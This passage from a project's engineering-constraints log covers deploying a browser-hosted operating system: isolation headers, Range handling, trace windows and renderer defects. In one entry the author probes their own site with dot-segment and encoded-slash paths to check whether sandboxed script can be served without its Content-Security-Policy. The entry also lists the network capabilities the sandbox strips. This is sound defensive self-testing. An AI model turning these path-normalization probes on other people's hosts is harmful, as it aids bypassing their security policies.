    global whether or not shared memory can be constructed; it now asserts an atomic op on a
    SAB-backed view.
    **Three collisions block it, each measured on 2026-12-11:**
    (a) **That branch sets `--root` default to `www`**, and `main`'s is `REPO`. The repo-root
    default is deliberate and documented — `www/m0.html` imports `/src/abi.mjs` and `/bench/...` and
    cannot be served from `./www` — so the branch's `www/_headers` placement is right for ITS server
    and wrong for `main`'s, which reads `<root>/_headers` and exits at startup when it is absent.
    (b) **`ISOLATION_HEADERS` is a contract the branch deletes.** `scripts/check.py` imports it in
    four places as "the one definition of the pair; it is imported, never restated", and the branch
    replaces the constant with a loader. Deriving `ISOLATION_HEADERS` from `_headers` satisfies
    both. (c) **`Handler.isolation_headers` defaulting to `()` puts nothing on the wire for the
    suite.** `check.py` constructs `Handler` and `Server` directly and never runs `main()`.
    **check.py's own preflight gate caught this and refused to measure**: *"serve(isolate=True) did
    not put COOP and COEP on the wire … nothing was measured, so the absence of failure means
    nothing"*. Resolving (a)-(c) still left **10 passed / 10 failed / 14 BROKEN**, so the remaining
    cause is in `www/index.html`'s preflight rewrite and is unmeasured. The cherry-pick was
    reverted; `e379076` is green at 33 of 34. The next attempt should port the IDEA rather than the
    commit.

342. **A double-click can fail to re-list under suite load, which is a third intermittent and not a
    defect in `files`.** `scripts/check.py --only m18` is 38 of 38 run alone, twice, measured
    2026-12-11 — and the same check inside a full sweep reported two clauses red,
    `theTreeIsTheFixture` and `theDirectoryReListed`, with `childRows` identical to `rootRows`: the
    double-click was delivered and the window did not re-list. It joins constraint 338's
    `/usr/bin: ENOENT` (about 1 run in 4) and the `syscall` check's p99 latency ceiling (about 1 in
    3 on a loaded machine). **All three are load-shaped and all three pass alone**, so a single red
    in a full sweep is not evidence about the tree until the check is re-run by itself —
    `docs/PRACTICES.md` P8's rule, and these are its three live signatures.

343. **A publish manifest derived from imports ships a half-product that boots, and only a check
    that boots the assembled bytes can see it.** `www/index.html` names exactly one absolute path,
    `/www/shell.mjs`, so a static scan of the page's module graph reaches `www/` and `src/` and
    stops. **But the kernel fetches by URL at run time**, and `BENCH_ENTRIES` in
    `src/kernel/providerfs.mjs` maps four `bench/*/program.mjs` files into `/bench`, mounted
    whenever `cfg.bench === 1` — which `www/shell.mjs`'s `bootShell` passes for the landing desktop.
    Those four files are OS filesystem content and not harness, however their path reads.
    **Measured 2026-12-11 with those rows omitted from the manifest**: the site reported
    `phase: live`, `errors: []`, drew its icons, and `/proc/mounts` came back one mount short —
    `/bench` absent, nothing refused anywhere, no console error.
    So a publish manifest MUST name the run-time rows, and it MUST derive them from
    `providerfs.mjs` rather than restate them — `scripts/publish.py`'s `PROVIDER_MANIFEST` parses
    all 62 `path:` rows by regex and refuses an empty parse. The gate is
    `bench/m30-endpoint/probe.py`'s `theKernelMountedEveryTreeItAdds`, and
    `scripts/publish.py --omit providers` is the world: **16 of 17, moving exactly that one clause
    while every other clause including the desktop's own icons stays green.** That narrowness IS the
    finding — every reading short of booting the assembled directory calls this site shippable.
    **Three defects in the publisher itself were found by RUNNING its refusal paths**:
    `shutil.rmtree` on an arbitrary `--out` (a planted `precious.txt` proved the guard), a leak
    branch made unreachable because `md` and `js` were missing from the reference extension set,
    and — once that was widened — a second unfetched reference the first draft could not see. The
    two remaining unfetched references are attack fixtures for capabilities
    `src/libos/lockdown.mjs` deletes, and each allowance carries a GUARD needle in that file so it
    expires loudly rather than becoming a stale exemption.

344. **A deployed origin serving a subdirectory of the repository answers 200 and boots nothing,
    and the whole suite is green through it, because every registered check serves the repository.**
    Measured 2026-12-11 against <https://nickchafy.com/>, whose Cloudflare Pages output directory
    was `www`:

    | request | answer | what it costs |
    | --- | --- | --- |
    | `/` | 200, `text/html`, 15,410 bytes | the landing page, so it LOOKS like the product |
    | `/www/shell.mjs` | **404** | the ONE module `www/index.html` imports |
    | `/src/abi.mjs` | **404** | the kernel, the ABI and the window manager, all of it |
    | `/_headers` | **404** | so neither COOP nor COEP was on the wire |
    | `Cross-Origin-Opener-Policy` | **absent** | `SharedArrayBuffer` is undefined — no kernel is constructible |
    | `/shell.mjs` | 200 | which is what identifies the root as `www/` |

    **Each of the three is independently fatal and all three were live at once.** The page's own
    refusal text already named the cause — *"Serve the repository root (`scripts/serve.py`): `/src/`
    sits outside `www/`"* — which is the one reason the failure reads as a sentence rather than a
    blank screen (283's rule paying out at the host).
    **`scripts/serve.py --root` is why no check could see it.** Every registered check and every
    bench harness serves the repository root, where `/src/` and `/www/` are both reachable, so the
    suite measures a world no reader visits. This is constraint 40's second-engine bill arriving for
    the SERVER instead of the browser: a gate on the path a reader takes has to BE that path.
    `bench/m30-endpoint/probe.py` boots the ASSEMBLED directory for exactly this reason — 18 of 18
    on `scripts/publish.py`'s output, and 0 on the directory that was deployed.
    **The origin is an assets-only Worker and the directory is named in the repository**:
    `wrangler.toml`'s `[assets] directory = "./build/publish"`, with no `main`, because the whole
    product is static files. The failure mode of forgetting the build command is a deploy that FAILS
    rather than one that publishes a half-product, because `build/publish` will not exist. That
    asymmetry is the whole reason to commit the file.
    **The first attempt failed for a third reason and the build log named it.**
    `python3 scripts/publish.py` ran clean on Cloudflare's own image — 113 files, 2.5 MiB, 0.7 s,
    *"Success: Build command completed"* — and then `npx wrangler deploy` answered *"Missing
    entry-point to Worker script or to assets directory"*, because a Worker deploy wants a script or
    an `[assets]` block and the file declared neither. **The error printed the fix verbatim**, which
    is why that config is confirmed by wrangler 4.173.1 itself rather than by a local dry run — the
    local Node here is 18.20.2 and wrangler 4 requires 22.19.0.

345. **A Worker serving static assets applies `_headers`, and the two settings that would silently
    disarm it are both left at their defaults on purpose.**
    [Cloudflare's static-asset headers](https://developers.cloudflare.com/workers/static-assets/headers/)
    honour a `_headers` file at the assets root, in exactly the form `scripts/publish.py` generates
    — which is what makes COOP and COEP, and therefore `SharedArrayBuffer`, reachable without a
    Worker script. Two keys in `wrangler.toml` would take it away with no error anywhere:
    - **`run_worker_first` MUST NOT be set.** Cloudflare does not apply `_headers` to a response a
      Worker generates. Turning it on drops both isolation headers and with them every kernel in the
      system, and the page's own preflight is the only thing that would report it.
    - **`not_found_handling` MUST stay `"none"`.** `"single-page-application"` answers 200 with
      `index.html` for every unmatched path, so `/CLAUDE.md` and `/docs/CONSTRAINTS.md` would serve
      the operating system in their bodies. The twelve "is not published" clauses in
      `bench/m30-endpoint/probe.py` are the gate.
    **Neither is a line of configuration, which is what makes them worth writing down**: an absent
    key leaves no trace in a diff, so the reason it is absent has to live beside it. Both are
    recorded in `wrangler.toml`'s own comments.

346. **M6 is two halves and only one of them travels in the files, so the deployed process realm had
    No policy at all and every registered check was green through it.**
    `src/libos/lockdown.mjs` strips a process realm's bindings and ships with `src/`. The realm's
    Content-Security-Policy is a response header (187, 188), so it exists only where a server sends
    it — and it was sent by `scripts/serve.py` and by nothing else. Measured 2026-12-11 against
    <https://nickchafy.com/src/libos/process.mjs>: `HTTP/2 200`, both isolation headers on the wire,
    **no `content-security-policy`**.
    **What that cost is nameable, because `TARGETS` does not cover it.** `lockdown.mjs`'s list
    removes `fetch`, `XMLHttpRequest`, `importScripts`, `indexedDB`, `caches`, `WebSocket` and
    `Worker`; it does NOT remove `eval` or `Function`, and nothing in the realm bounds a computed
    `import(expr)`. Those three are the policy's alone — `script-src 'self' blob:` carries no
    `'unsafe-eval'` — so every deployed process realm could evaluate text no linker checked, which
    is the whole of what 187 and 199 bought. 344's shape exactly: the fault is in a response header,
    and every check serves `serve.py`.
    `scripts/publish.py` now generates a SECOND `_headers` rule, `PROCESS_REALM_RULE`, derived from
    `serve.py`'s `PROCESS_REALM_PREFIX` and carrying its `PROCESS_REALM_CSP`.
    **The scope is the design and A wider rule would break the system rather than over-apply**:
    `connect-src 'none'` on `/src/kernel/kernel.mjs` stops the kernel fetching a provider, and on
    the document stops it loading at all. So `/*` MUST carry no policy, and that is a SEPARATE
    clause from the policy being present — `bench/m30-endpoint/probe.py`'s
    `theHeadersFileCarriesTheProcessRealmPolicy` and `theHeadersPolicyIsScopedToTheRealmAlone`, one
    control each.
    **And it is measured now: Matching and selection agree.** With the rule deployed, on
    `https://nickchafy.com` with `curl --path-as-is -sSI`: `/src/libos/process.mjs` answers 200 with
    13,691 bytes AND the policy; `/src/kernel/../libos/process.mjs` answers 200 with the SAME 13,691
    bytes AND the policy; `/src/libos/../kernel/kernel.mjs` answers 200 with 121,085 bytes and NO
    policy. So Cloudflare normalizes a path for `_headers` matching by the same rule it normalizes
    it for asset selection, and the silent direction below — realm bytes with no policy, reached as
    `/src/kernel/../libos/process.mjs` — does not exist on this host. It is a host behaviour and not
    a guarantee: Cloudflare documents the two separately, so a host change can reopen it, and the
    three commands are kept in `MILESTONES.md` §M30 to be re-run rather than trusted.
    **What this leaves, and it is the same class `_in_process_realm` exists for.** `serve.py` tests
    the resolved file because an adversarial review measured `GET /%2fsrc/libos/process.mjs` serving
    the realm's bytes with no policy. A host's `_headers` matcher is a PATH matcher, so the two
    agree only as far as the host normalizes a path for header matching by the same rule it
    normalizes it for asset selection, and
    [Cloudflare](https://developers.cloudflare.com/workers/static-assets/headers/) documents neither
    jointly. Measured on the live origin with `curl --path-as-is`, BEFORE the rule was deployed and
    therefore about SELECTION only: `/src/kernel/../libos/process.mjs` answers 200 with 13,691 bytes
    (the realm's own script), `/src/libos/../kernel/kernel.mjs` answers 200 with 121,085 bytes (the
    kernel), `/%2fsrc/libos/process.mjs` and `/src//libos/process.mjs` answer 307 to the canonical
    path, and `/SRC/libos/process.mjs` answers 404. So dot segments resolve before selection in both
    directions and the `%2f` dodge is redirected rather than served. If matching and selection ever
    disagree, the failure is silent in the direction that matters: realm bytes with no policy,
    reachable as `/src/kernel/../libos/process.mjs` — which is the reading taken above, and the
    three `curl --path-as-is` commands that take it are in `MILESTONES.md` §M30.

347. **A static host MAY ignore `Range`, so "every 200 is a broken provider" is a client defect —
and
    it took the whole filesystem down on the deployed origin with the suite green.**
    [RFC 9110 §14.2](https://www.rfc-editor.org/rfc/rfc9110.html#section-14.2) says a server MAY
    ignore a `Range` header. Measured 2026-12-11,
    `curl -sSI -H 'Range: bytes=0-15' https://nickchafy.com/src/libos/syscall.mjs`: `HTTP/2 200`,
    the whole 46,729-byte object, with no `Content-Range` and no `Accept-Ranges`. All 111 product
    files answered 200, so nothing was missing, and the kernel's own notes read:

        /usr not mounted:   ENODEV src/libos/syscall.mjs: provider local failed its capability probe: range-ignored (status 200)
        /etc not mounted:   ENODEV src/skel/Desktop/programs.desktop: ... range-ignored (status 200)
        /bench not mounted: ENODEV bench/m4-fs/program.mjs: ... range-ignored (status 200)

    ...so `seed.why` read "there is no base to copy: /usr is not mounted" and the desktop died with
    `Error: /src/bin/term.mjs opened 0 of 1 window(s) within 10000 ms`.
    **The refusal was right for the host it was written against and wrong for a spec-compliant
    one**: `REJECTED_PROVIDERS.unpkg` records a CDN that answered a 100 B request with 999 B, which
    is a cost no caller can bound; the page's own origin is bytes the document already paid for. So
    range-optionality is a declared per-row capability (`rangeOptional` on `PROVIDERS.local`) and
    never a fallback — a remote 200 is still `range-ignored` and still refuses the mount, and
    `bench/range-optional/probe.mjs --control remote-declares` is the world that proves those
    clauses are coupled to the row rather than to a constant.
    **What it costs is the probe and not the mount, measured at the socket**
    (`bench/range-optional/probe.mjs`, node 18.20.2, two real `scripts/serve.py` origins, no cache):
    `mountProvider` reads every object with `offset 0, length READ_CEILING` = 1 MiB and the largest
    manifest object is 438,287 B, so a 206 already carries the whole object. The delta is exactly
    each mount's probe, which asks for 64 B and is sent `entries[0]` whole:
    **+46,665 / +15 / +14,511 = 61,191 B per boot, +4.53%**. The HTTP cache's effect on that figure
    is NOT measured and is claimed nowhere.
    **And it costs evidence, which is the part that is not A byte count.** A `Content-Range` says
    the response IS the object asked for; a 200 says nothing. Three facts remain checkable and are
    checked — not redirected, inside `maxObject`, covers the window — and the first was earned the
    hard way: `scripts/serve.py` passes a DIRECTORY through to the whole-file path and 301s it, so
    `probeProvider("local", "src/kernel")` answered ok with 1,254 B of `<!doctype html>`, acceptable
    as a file's bytes and spawnable at the default `0o555`. **One case stays undetectable**: a host
    answering 200 with a fallback document for every unmatched path mounts 56 copies of it
    (measured: 13,216 B, verdict `range-ignored-sliced`). The capability probe used to be a second
    line of defence against `not_found_handling = "single-page-application"` and no longer is —
    345's comment and `bench/m30-endpoint/probe.py`'s twelve "is not published" clauses are the only
    one. **And there is A 15-byte margin nobody would see coming.** The probe's window is 64 B, and
    a manifest's `entries[0]` shorter than that reports `object-shorter-than-probe` from a
    Range-ignoring origin. `ETC_ENTRIES[0]` is `src/skel/Desktop/programs.desktop` at **79 bytes** —
    15 above the window — so shortening that file stops `/etc` mounting on the deployed origin.
    `src/kernel/providerfs.mjs` and `providers.mjs`'s `want = 64` default are the two addresses.
    **No registered check could see any of it, and that is 344's bill at A new door**: every check
    in `scripts/check.py` is served by `scripts/serve.py`, which implements 206, so the suite
    measured the harness's own capabilities. `scripts/serve.py --ignore-range` is the world as a
    server switch — the third one beside the headers and the policy — and `bench/range-optional/` is
    the gate: `probe.mjs` is 22 clauses over two real origins with three controls, `drive.py` is 9
    over the bare URL in Chrome, and `drive.py --prove-failure` reproduces the three notes above
    byte-identically.

348. **One probe carrying N capabilities MUST report its own fault, or one fault is rendered as N
    Missing capabilities — And the reader is sent to the wrong layer.** `www/index.html`'s preflight
    measures three things inside a dedicated worker built from a `blob:` URL, because an OPFS sync
    access handle and `Atomics.wait` exist nowhere else. Its failure paths were
    `resolve({ error: true })` and `resolve({ timeout: true })`, both discarding the reason, so each
    of the three rows fell back to its own "this capability is absent" string. A reader reported
    *"3 required capabilities missing. The kernel cannot boot."* against `https://nickchafy.com/` in
    Firefox, naming `worker is isolated`, `OPFS sync handle` and `createSyncAccessHandle failed in a
    dedicated worker`, and `Atomics.wait is unavailable`.
    **The report itself carried the diagnosis and the page did not.** The two detail strings were
    the FALLBACKS and not `workerProbe.syncError`/`blocksError`, so neither key was set, so the
    worker's own `try` blocks never ran; and had the worker run un-isolated, `new
    SharedArrayBuffer(8)` would have thrown and SET `blocksError`. One fault, three rows. The
    page-side rows were all green, so that browser was isolated and SAB-capable.
    **The deployed origin was not the cause, measured.** Firefox 156 headless over WebDriver BiDi
    against `https://nickchafy.com/`, `build/publish` served locally, and the repo's `/www/`:
    `crossOriginIsolated true`, `preflight: "ok"`, 10 rows, zero MISSING, and the capability worker
    answering `{isolated: true, sync: true, blocks: true}` in all three. A classic worker built the
    same way answered identically, so `type: "module"` is not the discriminator either.
    **So the row is named once and says unmeasured rather than absent**, carrying the `ErrorEvent`'s
    message, filename and line — and the no-message branch is written out rather than interpolated,
    because 206 measured Firefox answering a policy refusal with an error event carrying no message,
    no filename and line 0 — and `bench/shell-landing/firefox-preflight.py --control no-worker`
    MEASURED that shape rather than trusting it: Firefox's event for a worker that cannot load
    carries no message, so the fault reads "it failed to run, and the error event carried no
    message". The boot still refuses: a kernel cannot start on three capabilities nobody
    established. `report.workerFault` is what a harness reads, and the gate is
    `bench/shell-landing/firefox-preflight.py` — 7 clauses, `--url` so the deployment and a local
    tree are read by the same clauses, and two controls breaking the asynchronous and synchronous
    branches separately because one `catch` is not the other.
349. **A pty write is a main-thread render, so a program's write size is the desktop's
    responsiveness — and a per-line writer at a prompt took the whole session.**
    `writeOutput` in `src/kernel/pty.mjs` calls `#wakeMasters` on every successful push, and
    `src/bin/term.mjs` turns one `read(master)` into one display list posted to the main thread
    however few bytes it read. So the cost of reaching a reader's screen is paid per write and not
    per byte, and a program's choice of write size is not a performance detail — it is how much of
    the main thread the program spends.
    Measured 2026-12-11, Chrome headless, `bench/m31-bin/probe.py`: `src/bin/yes.mjs` with a cap of
    1,000,000 WRITES of `y\n` at the landing prompt never returned a prompt and the page **could not
    answer a `page.evaluate("1")` at all**, against **1.3 ms** for the same program writing a
    `MAX_INLINE` block. The terminal was never the problem — it held 797 characters, its own
    `MAX_LINES` 400-line cap — and lowering the cap to 10 writes brought the prompt back in 0.21 s,
    which is what put the cause in the loop rather than downstream of it.
    **The reduction is bounded by `PTY_OUTPUT_BYTES` and not by the block**, which are two numbers
    and only the second one bounds the renders: `libos.write` is a short-count loop and the ring is
    16,384 bytes, so a 65,404-byte block is four syscalls and four wakes. A bigger block cannot
    improve on it and a smaller one would.
    **And it is why responsiveness is the program's business and not only the shell's.** The
    reader's stop is Ctrl-C; SIGINT is fatal by default so the kernel applies the disposition
    itself, but the byte has to travel the main thread to get there. A program that starves the main
    thread has taken away the only thing that stops it.
    **No registered check could see it**: the suite runs `yes` only inside `yes | head -1`, where
    the reader closes the read end and SIGPIPE kills the writer in two writes, so the check asserts
    the PIPELINE and the defect is in the program alone. `bench/m4-fs/program.mjs` does not even use
    the file — it stages its own inline `yesStage` — so the one harness the old header named was
    never exercising it.
    **And the bound on such a writer MUST be in the unit its reader counts, which is lines, and
    the last block MUST be clamped.** The fix's first cap was 2,000,000 bytes, which for `y\n` is
    the same cap — 2,000,000 bytes is 1,000,000 two-byte lines — and for nothing else: measured
    over `y` / `ab` / `hello`, a byte cap gives 1,013,762 / 675,831 / **337,900** lines, a 3x
    spread on an argument nobody varies. A block-writing program converting between the two units
    is how that happens, which is 302's "indexed in the unit the op carries" at a new door.
    **A cap tested per block is not the figure it names.** `while (offered < LINE_CAP)` with
    `offered += perBlock` can only land on a multiple of `perBlock`, so it overshot by up to
    `perBlock - 1`: 1,013,762 for `y` (+1.38%) and 1,002,800 for `yes hello` (+0.28%). Clamping the
    last block to `LINE_CAP - offered` lines answers exactly 1,000,000 for every argument,
    measured, and a sub-multiple of the line length is still whole lines.
    **The overshoot was a wrong number in a diagnostic and not a changed stream**, which is the
    part worth getting right before rushing a fix: a pipeline's reader closes during the first
    block, so SIGPIPE arrives on write 1 or 2 and the cap is never consulted. `offered` escapes
    only on the never-stopped path, which is the report the cap exists to print.

350. **A mount read one object per round trip, so the filesystem's cost was latency x manifest
    length — and it only missed the staging ceiling over a real network.**
    `mountProvider` in `src/kernel/providerfs.mjs` awaited `readRange` inside a `for` over the
    manifest, so a mount cost one round trip per object: 62 rows over three mounts (`USR_ENTRIES`
    56, `ETC_ENTRIES` 2, `BENCH_ENTRIES` 4) plus one capability probe each. On loopback that is
    free; on the deployed origin it is the boot.
    Measured 2026-12-12, cold headless Chrome with the cache disabled, five boots each:
    `https://nickchafy.com/` took **5.21 / 6.39 / 6.32 s** against **0.85-1.04 s** from
    `scripts/serve.py --root build/publish --ignore-range` on loopback. `www/shell.mjs` stages a
    program behind a 10,000 ms ceiling, so a GOOD deployed boot spent ~60% of its budget waiting and
    **one boot in five crossed it** — reported by a reader as
    `Error: /src/bin/term.mjs opened 0 of 1 window(s) within 10000 ms`, and once as
    `no process took WROLE_DESKTOP within 10000 ms`.
    **The host was not at fault and the first measurement said it was.** A burst of all 62 manifest
    rows answered **372/372 with a 200 and a body**. An earlier sweep reporting 403 on every
    `src/bin/*.mjs` was the RIG: Cloudflare bot rules refuse `Python-urllib`, measured side by side
    as urllib 403 against a browser UA 200 with 15,047 B.
    **The fix is bounded concurrency, and what it costs is determinism of the error.** Serially the
    thrown failure was always the earliest failing object, because nothing after it was requested;
    with reads in flight several fail in one batch, so `mountProvider` collects failures by index
    and throws the lowest — the row a serial read would have stopped on.
    `bench/m3-provider/probe.mjs` asserts the path in that message, and two objects failing together
    are scored over twelve runs because a scheduling-dependent answer can agree by luck.
    **What it buys is ~5x and is measurable without a network.** The real `mountProvider` against a
    `fetchImpl` that sleeps a fixed interval, node 18.20.2: at 80 ms, `/usr`'s 57 requests took
    **891 ms against 4,560 ms serial (5.12x)**; at 40 ms, **453 ms against 2,280 ms (5.03x)**. The
    ceiling is `READ_CONCURRENCY` less the probe, which is serial by design.
    **`READ_CONCURRENCY` is 6 for a measured reason not its own**: constraint 212 records `fetch`
    reporting a refused connection as `TypeError: Failed to fetch` with no status, and a page
    outrunning a listen backlog is how that happens. Six is HTTP/1.1's per-origin ceiling, so it is
    no more than the browser already opens for the page's modules.
    **No registered check could see it, which is 344's and 347's bill a third time**: every check is
    served from loopback, where 62 round trips cost under a second. The gate is
    `bench/m3-provider/probe.mjs` for the mechanism, and the boot figure above is the only reading
    that needed a real network.

351. **The branch that reports a refusal is the one nothing exercises, so a typo in it is a kernel
    panic a reader reaches by dragging two files.**
    `82f4e7c` (2026-12-04) split `src/kernel/hostfiles.mjs`'s one refusal counter into four and
    typed `r` where three arms needed `at`. A module is strict, so reading an identifier no scope
    declares is a `ReferenceError`; `deliver`'s per-file loop is not inside a `try`; and
    `src/kernel/kernel.mjs`'s `handle()` turns a throw into `panic`, which stores `K_PANIC` and
    marks EVERY live process `ST_KDOWN`. So the code that reports one refused file killed the whole
    operating system, and it sat in `main` for a week.
    **What hid it is the order of the arms.** `-ENOSPC` is tested first and is the only arm that
    never evaluates the undeclared name, so every drop that LANDS — which is every drop any check
    made — ran the one safe branch. 34 of 34 registered checks, their inversion and both engines'
    gates were green over it.
    **The gesture that reaches it is two files of one name in one drop**, which `#stageOne`'s own
    docstring already named as reader-reachable (a Finder search view drags `a/x.txt` and `b/x.txt`
    as two `x.txt`). `excl: true` makes the staging mount answer EEXIST, which is the only route to
    -EINVAL from the STAGING path rather than from `checkName` — and `UPLOAD_ESCAPE`, the EINVAL the
    suite already asserted, is refused before a byte is written, so the two are not one branch.
    Measured 2026-12-11, `bench/m28-upload/probe.mjs` under node 18.20.2 against a REAL `TmpFS` and
    a real `MountTable`: `ReferenceError: r is not defined`, with the first file staged and the
    gesture never delivered.
    **A counter in that chain is dead and the same measurement found it.** `stats.refusedLongName`
    has no reachable caller: `checkName` bounds a name in BYTES (`src/kernel/hostfiles.mjs:78`,
    deliberately — a `dirent`'s name field is bytes) and the VFS bounds it in CHARACTERS
    (`src/fs/vfs.mjs:326`, `:596`, `:609`), and a string's byte length is never below its character
    length. So a name the VFS would refuse ENAMETOOLONG was already refused before staging. It is
    recorded rather than asserted: a clause over a counter that stays 0 forever is a tautology.
    **Both gates are needed and neither alone covers it.** `scripts/check.py --negative
    refusal-counter-undeclared` serves the typo and moves EXACTLY the two duplicate-name clauses
    with 20 intact, which is the product reading; `bench/m28-upload/probe.mjs --control
    broken-counter` is the same world under node and declares the subset per clause, holding `the
    first file still landed` beside it — the positive control that tells a reported refusal from a
    frame that died on file one.

352. **Reading `/dev/trace` is a window, and the window's size is the largest that fits one reply —
    derived, not chosen. N records is N/2 *complete* calls but not a bound on rows.** The ring holds
    524,288 (`TRACE_FLOOR_BYTES / TRACE_RECORD_BYTES`) and one read cannot carry them, so
    `TRACE_RENDER_LIMIT` (`src/kernel/devfs.mjs`) caps it. Two records per syscall makes N/2
    complete calls — but **the window's edge splits pairs**: an exit whose enter was overwritten and
    an enter whose exit has not happened yet are each one row from one record, so a window of N
    records carries between N/2 and N rows. Measured on a real desktop through `www/m32.html`: **256
    records, 130 rows, 3 enters lost, 3 in flight**, which turned a clause written as `windowCalls
    <= 128` red. The honest bound is `rows <= records`. **The limit was 256 and is now derived from
    `MAX_INLINE`, which this entry recorded as owed and is the correction.** 256 was a round number
    using about a third of the reply; the cost was a reader's, and only a reader's — see 353. It is
    now `(MAX_INLINE - TRACE_HEAD_MAX) / TRACE_ROW_MAX`, where `TRACE_ROW_MAX` is a worst-case row
    the renderer BUILDS from its own field list. **693 records, 94 B/row, 346 complete calls: 2.7×
    the old window at 93.6% of the reply.** **Widening the window is the only fix for 353 that costs
    no syscalls** — it is more bytes in a read a reader already pays for, where sampling faster adds
    calls of the observer's own to the trace it is reading (`src/bin/strace.mjs`' census measures
    that share). **And a row bound MUST be built, not added up: two derivations of it were wrong
    before one was right.** Summing eight guessed field widths came out 6 B short — `t` is
    `toFixed(3)` on a month of uptime, 14 B and not the 10 a glance suggests — giving a limit **7.3%
    past `MAX_INLINE`**. Bounding `nr` and `pid` by the highest syscall number and process id that
    exist TODAY came out 2 B short: right about this system, wrong about the record. Every field is
    bounded by its record type now. **Both were caught by `bench/m32-strace/probe.mjs`, which
    constructs its own worst row and does not import the kernel's**, and the clause that keeps them
    independent is `the kernel's own row bound is not narrower than this measurement`. **Widening it
    broke two negative controls, and that is the price of a window nothing can outrun.** The orphan
    clauses were about a window's EDGE, and they had been reaching one by accident: a 256-record
    window on a live desktop wrapped between captures, so an exit whose enter was gone was always
    there to be found. At 693 a quiet desktop never gets there. `scripts/check.py --negative
    naive-pairing` then reported *"it HELD under this control"* over a tree the control had
    correctly altered, and `bench/m32-strace/probe.mjs`'s own fixture measured `0 orphan exit(s)` —
    it had been dropping one rendered row to land on an exit, which is only right while `records -
    limit` is even. **An edge a reader reaches by luck is not a control**, so both ends now ASK for
    one: the probe lands on an exit by testing the row, and `strace --window N` is a declared
    control flag that narrows the READER's own window and lands it on an exit too. `www/m32.html`
    passes `--window 120` in every world, because a control can only move a clause the base world
    states for a real reason.

353. **A trace reader loses records the ring never dropped, and `dropped` cannot see it.**
    `TraceRing.dropped` is derived from how far the ring has lapped, so it counts records the RING
    overwrote. A reader that samples slower than its window is wide loses records the ring still
    holds — measured in `bench/m32-strace/probe.mjs`: **256 records missed between two reads while
    `dropped` read 0**, at the 256-record window of the time; 352's widening reduces the rate and
    removes none of the mechanism, because a window of any size can be outrun. The only thing that closes it is `seq`, which is monotonic and survives the
    wrap, so the gap is `thisWindow.oldest.seq - (lastSeen.seq + 1)`.
    **And the loss line owes both directions, each asserted where its world exists.** The page's
    clause was *"no loss is reported when nothing was lost"* — a disjunction that a reader at an
    edge satisfies by its FIRST term, so it stopped asserting anything the moment `www/m32.html`
    started passing `--window`. The silent half is now `bench/m32-strace/drive.py`'s, over the BARE
    URL where nothing is lost, and the loud half is the page's, where records provably were. **The
    loud direction had no clause at all before**, and `www/m32.html`'s own reading of the census was
    two captures stale: it took the FIRST line drawn and not the newest, which is the paint from
    before any loss could have happened.
    **They are two different losses and a view owes both.** `src/bin/strace.mjs`' census publishes
    `ring dropped` and `I missed` as separate figures for that reason, and
    `scripts/check.py --negative no-census` is the world that publishes neither — which is
    `MILESTONES.md` §D7's own negative control: *"a trace view that silently drops records shows a
    clean picture of a broken system."*

354. **`renderTrace` omits `callid`, so a reader of the text joins an exit to an enter by
    `(pid, nr)` — and an orphan exit MUST be given no duration, because the naive reading invents
    zero.** The 32-byte record carries `TR_CALLID` (`src/kernel/trace.mjs`) and the rendered row
    does not print it, so two concurrent calls of the same pid and syscall cannot be told apart from
    outside. The join is correct for every overlap this kernel can produce — a process is parked in
    the one call it issued — and that assumption is DECLARED in `src/bin/strace.mjs` rather than
    hidden, because a second kernel-side issuer would break it silently.
    **The orphan is the measured half.** A window's oldest rows can be exits whose enters were
    overwritten. Dating one from the window's own start stamp gives **`0.0 µs`** — the orphan IS the
    window's oldest row, so the subtraction is its own stamp minus itself — and a `0.0 µs` cell
    reads as a call that returned instantly, where a withheld figure reads as one the window cannot
    account for. `bench/m32-strace/probe.mjs` asserted a POSITIVE invented duration first and was
    falsified by its own run; `--negative naive-pairing` is that world, scored on `orphansDated`
    rather than `orphanExits` because an orphan EXISTS in both worlds and only one dates it.

355. **`DLT_ELLIPSIS` and a text run's `a5` are specified by the ABI and not implemented by the
    renderer, so every `maxWidth` in every program bounds nothing.** `src/abi.mjs` states of a
    `DL_TEXT` op that "a5 IS READ ONLY UNDER `DLT_ELLIPSIS`, where it is the run's maximum width in
    surface px". `src/wm/surface.mjs`'s text path is `this.g.fillText(got.text, op.a0, op.a1)` and
    nothing in that file reads `op.a5` for a text op — `grep -n a5 src/wm/surface.mjs` answers only
    the two `lineWidth` reads for the stroke ops.
    **Four programs pass the flag and believe it**, so the defect is live and visible:
    `src/bin/files.mjs` at nine sites, including a Details column whose own comment calls the flag
    "the ABI's answer to 'this run may be wider than the room it has'", plus
    `src/bin/editor.mjs` and `src/bin/img.mjs`. A long filename overruns its column, its
    neighbour and the surface edge in silence.
    **MEASURED on `www/m32.html` at dpr 2** before the program clipped its own strings: two runs
    the flag was supposed to keep apart sat on one baseline at x=[479,828] and x=[485,1280] for
    eleven of twelve lessons, and a key line ran 20 px past a 1296 px surface. The only check in
    this repository that can see the class is `bench/m32-strace/drive.py`'s layout pass, which reads
    `Surface.runs` — the renderer's own record — and asks whether two runs share a baseline and
    overlap; an account cannot, because the figures are all correct while the pixels are on each
    other. `src/bin/strace.mjs`' `clipTo` is the per-program answer until the renderer learns the
    flag, at which point it clips to the same width and nothing moves.

356. **A result row has seven field names the kernel owns, and a program that uses one gets the
    kernel's value with no error anywhere.** `src/kernel/kernel.mjs` builds a process's result row
    as `{...m.data, pid, calls, replies, errors, sinkBytes, sinkSum, sinkWrites}` — the spread
    FIRST and the kernel's own fields LAST, under its own comment: *"THE KERNEL'S OWN FIELDS GO
    LAST, so a program cannot forge them"*. That is deliberate and correct; what it also means is
    that an account field of the same name is silently replaced.
    **Measured in M32**: `src/bin/strace.mjs` published `pid` for the process a reader had drilled
    INTO and `calls` for the number of enters in its snapshot. Both came back as the kernel's —
    `pid` read 3 where the program had set 0, and `calls` read a lifetime syscall count where the
    program meant a window's enter count. **Both are plausible integers standing where the
    program's answers should be, which is the worst shape a wrong number can take**: a clause over
    either asserts the kernel's fact while naming the program's. They are `intoPid` and `enters`
    now.
    `src/libos/process.mjs` reserves seven more the same way — `clock`, `realm`, `abiFingerprint`,
    `isolated`, `exiting`, `envKeys`, `envKinds` — spread after the program's data for the same
    reason. **Fourteen names in total, and a program's account MUST avoid all of them.** The
    earlier `win`/`fd` scare was NOT this: those are the program's own and came back intact
    (`win` 3, `fd` 0); what made `fd` read oddly is that a process spawned with no fd map gets 0
    for its first descriptor, which is a different fact and is recorded where it was found.

357. **A mount refused on any one failed read, so one transport failure anywhere in the manifest
    cost the whole filesystem.**
